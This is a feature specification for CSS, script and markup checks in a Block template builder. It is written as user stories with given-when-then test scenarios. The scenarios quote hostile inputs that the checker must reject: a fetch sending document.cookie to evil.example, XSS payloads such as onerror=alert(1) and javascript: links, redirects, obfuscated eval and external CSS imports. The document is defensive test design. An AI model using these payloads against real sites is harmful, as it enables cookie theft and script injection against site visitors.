# Feature: template-code-checks

**Status:** todo
**Side:** both
- backend: CSS scoper, script checker, markup checker, wiring into save and submit.
- front-end: inline errors, step warnings and a problem count.

**Mockup:** pending Q-tb-mockups, expected at `../ui/template-code-checks/` (error states). If shadcn defaults are accepted, the value becomes "none".

Tasks: [../tasks/template-code-checks/](../tasks/template-code-checks/) (01 to 06). Depends on [template-wizard](template-wizard.md) tasks 02 and 03. ADRs: [0013](../adr/0013-block-css-scoping-and-containment.md), [0014](../adr/0014-custom-block-markup-checks.md), [0015](../adr/0015-template-script-checks-and-csp.md). Open questions: [../decisions/template-code-checks-adr.md](../decisions/template-code-checks-adr.md) (Q-tb-scope, Q-tb-containment, Q-tb-script-check, Q-tb-libs), [../decisions/template-code-checks-feature.md](../decisions/template-code-checks-feature.md) (Q-tb-save-with-errors).

## Goal

On Save, scope all CSS and check all scripts and markup, then report errors per field. Submit is blocked until everything passes.

## Scope

**In scope:** CSS scoping and containment, script static checks, the markup allowlist and placeholder positions, storing `check_result`, the re-check on submit.
**Out of scope:** the public-origin CSP (specified, built later), the reviewer checklist UI, external libraries.

## User stories

**US-template-code-checks-1: CSS is scoped to and contained in its Block**
- **Story:** As the product owner, I want each Block's CSS confined to that Block, so that one Block cannot restyle or cover another Block or the page.
- **Scenarios:**
  1. Given Block 1 CSS `p { color: red }` and a paragraph in Block 2, When previewed, Then Block 1's paragraphs are red and Block 2's are not.
  2. Given Block CSS `body { background: black }`, When previewed, Then only that Block's area is black.
  3. Given `@import url(https://evil.example/x.css);`, When saved, Then the CSS field shows "@import is not allowed", and Submit is blocked.
  4. Given `} body { display:none } p {`, When saved, Then it shows a CSS parse error, and in the preview the other Blocks stay visible.
  5. Given `div { background: url(https://tracker.example/p.gif) }`, When saved, Then it shows "External URLs are not allowed".
  6. Given `div { position: fixed; inset: 0 }`, When saved, Then it shows "position: fixed is not allowed".
  7. Given Block 1 CSS `.big { position: absolute; top: 0; left: 0; width: 5000px; height: 5000px; background: red }`, When previewed, Then the red box is clipped to Block 1, and Block 2's text stays visible.
  8. Given `section { contain: none }`, When saved, Then it shows "The contain property is not allowed".
  9. Given Block 1 CSS `:root ~ section { display: none }` (or `body + * { display: none }`), When saved, Then it shows "Sibling combinators after :root, html or body are not allowed". If previewed anyway, Block 2 stays visible.
  10. Given `@layer base { p { color: red } }` or `@container (min-width: 1px) { p { color: red } }`, When saved, Then it shows "@layer is not allowed" or "@container is not allowed".
  11. Given `:host p { color: red }`, `:scope ~ p {}` or `& p {}`, When saved, Then each shows an error naming the selector part.

**US-template-code-checks-2: Scripts are checked**
- **Story:** As the product owner, I want scripts checked before review, so that scripts cannot exfiltrate data, reach cookies, reach other Blocks or redirect visitors.
- **Scenarios:**
  1. Given `root.classList.add('ready'); root.appendChild(document.createElement('span'))`, When saved, Then there is no error.
  2. Given `fetch('https://evil.example?c=' + document.cookie)`, When saved, Then the field lists "fetch is not allowed" and "cookie is not allowed".
  3. Given `window['ev'+'al']('1')`, When saved, Then it shows "window is not allowed".
  4. Given `location.href = 'https://evil.example'`, When saved, Then it shows "location is not allowed".
  5. Given `document.querySelector('.other')`, When saved, Then it shows "document.querySelector is not allowed; use root.querySelector".
  6. Given `root.ownerDocument.body.remove()`, When saved, Then it shows "ownerDocument is not allowed".
  7. Given `setTimeout("alert(1)", 0)`, When saved, Then it shows "setTimeout needs a function, not a string".
  8. Given `root.innerHTML = '<img src=x onerror=alert(1)>'`, When saved, Then it shows "innerHTML is not allowed".
  9. Given `function (`, When saved, Then it shows a syntax error with line and column.
  10. Given a script of 20 KB plus 1 byte, When saved, Then it shows "Script must be 20 KB or less".
  11. Given `this.document.body.remove()` or `setTimeout(function () { this.location = 'https://evil.example' }, 0)`, When saved, Then it shows "this is not allowed; use root or a local variable".
  12. Given `root.parentElement.nextElementSibling.remove()` or `root.closest('section').previousElementSibling.textContent = ''`, When saved, Then it lists "parentElement is not allowed" and "nextElementSibling is not allowed" (or "closest" and "previousElementSibling").
  13. Given `root.addEventListener('click', e => e.view.location = 'https://evil.example')` or `e => e.composedPath()`, When saved, Then it shows "view is not allowed" (or "composedPath is not allowed").
  14. Given `root.querySelector('a').click()` or `root.querySelector('a').href = 'https://evil.example'`, When saved, Then it shows "click is not allowed" (or "href is not allowed").
  15. Given `root.style.position = 'fixed'` or `root.setAttribute('style', 'position:fixed')`, When saved, Then it shows "style is not allowed; use classList" (or "setAttribute('style') is not allowed").
  16. Given `document.createElement('style')` or `document.createElement(tag)`, When saved, Then it shows "createElement accepts only an allowed tag name as a literal".
  17. Given `const s = '</script><img src=x>'`, When saved, Then it shows "The text </script is not allowed in scripts".
  18. Given `const location = 1; root.dataset.n = String(location)`, When saved, Then there is no error (a local variable does not trigger a false positive).

**US-template-code-checks-3: Markup cannot carry script or unsafe placeholders**
- **Story:** As the product owner, I want custom Block markup free of executable code and unsafe placeholder positions, so that all scripts go through the script check and User text can never become a link or script.
- **Scenarios:**
  1. Given fields `title` (text) and `coverPhoto` (photo) and markup `<h1>{{title}}</h1><img src="{{coverPhoto.url}}" alt="{{coverPhoto.alt}}">`, When saved, Then there is no error.
  2. Given `<img src="x" onerror="alert(1)">`, When saved, Then it shows "Attribute onerror is not allowed".
  3. Given `<script>`, `<iframe>`, `<a href="javascript:alert(1)">` or `<a href="&#106;avascript:alert(1)">`, When saved, Then each shows an error, and Submit is blocked.
  4. Given `<a href="{{title}}">Go</a>`, When saved, Then it shows "Placeholders are not allowed in href".
  5. Given `<div class="{{title}}">` or `<div data-x="{{title}}">`, When saved, Then it shows "Placeholders are only allowed in text, img src and img alt".
  6. Given `<img src={{coverPhoto.url}}>`, When saved, Then it shows "Placeholder attributes must be double-quoted".
  7. Given `<img src="{{title}}">`, When saved, Then it shows "src accepts only a photo field's .url".
  8. Given `<a href="https://example.com">About</a>`, When saved, Then there is no error, and the preview renders it with `rel="noopener noreferrer nofollow"`.
  9. Given `{{unknown}}` with no such field, When saved, Then it shows "Unknown field: unknown".
  10. Given `<p style="color:red">`, When saved, Then it shows "Attribute style is not allowed; use the Block CSS".
  11. Given `<video src="/placeholders/1.mp4">` or `<a href="https://example.com" target="_blank">`, When saved, Then it shows "Tag video is not allowed" (or "Attribute target is not allowed").
  12. Given `<img src="/placeholders/1.jpg" srcset="https://evil.example/a.jpg 2x">`, When saved, Then it shows "Attribute srcset is not allowed".

**US-template-code-checks-4: Errors are clear and work is not lost**
- **Story:** As an Admin, I want to see exactly what to fix, without losing work.
- **Scenarios:**
  1. Given a Block with a script error, When Ada clicks "Save", Then the draft is saved, the error shows under the Script field, and the step indicator marks that Block with a warning. *(Tied to Q-tb-save-with-errors = yes. If the answer is no: the save is rejected, the error shows under the Script field, and the stored script is unchanged.)*
  2. Given all errors are fixed, When she saves, Then the warning disappears and Submit for review is enabled.

## Acceptance criteria

- CSS:
  - parsed and prefixed, with an at-rule allowlist (`@media`, `@supports`, `@keyframes`)
  - no nesting, no `:host` or `:scope`, no leading combinators, no `~` or `+` after a mapped root
  - rejected: `position: fixed`, `contain`, `content-visibility`, external `url()`, `image-set()`, `</style`
  - Block roots carry `contain: paint`
- Scripts:
  - parse as a Program, stay within 20 KB, run in strict mode
  - no `this`, only allowlisted globals and members, no denied member names, no string timers
  - no `</script`
  - literal-only `createElement` and `setAttribute`
- Markup: passes the enumerated tag and attribute allowlist, and placeholders follow ADR 0012.
- Results are stored per field path. Submit requires zero errors, re-checked on the server.

## References

css-tree (https://github.com/csstree/csstree), acorn (https://github.com/acornjs/acorn), parse5 (https://github.com/inikulin/parse5), GrapesJS component scripts (https://grapesjs.com/docs/modules/Components-js.html), Webstudio HTML Embed as the counter-example (https://docs.webstudio.is/university/core-components/html-embed).
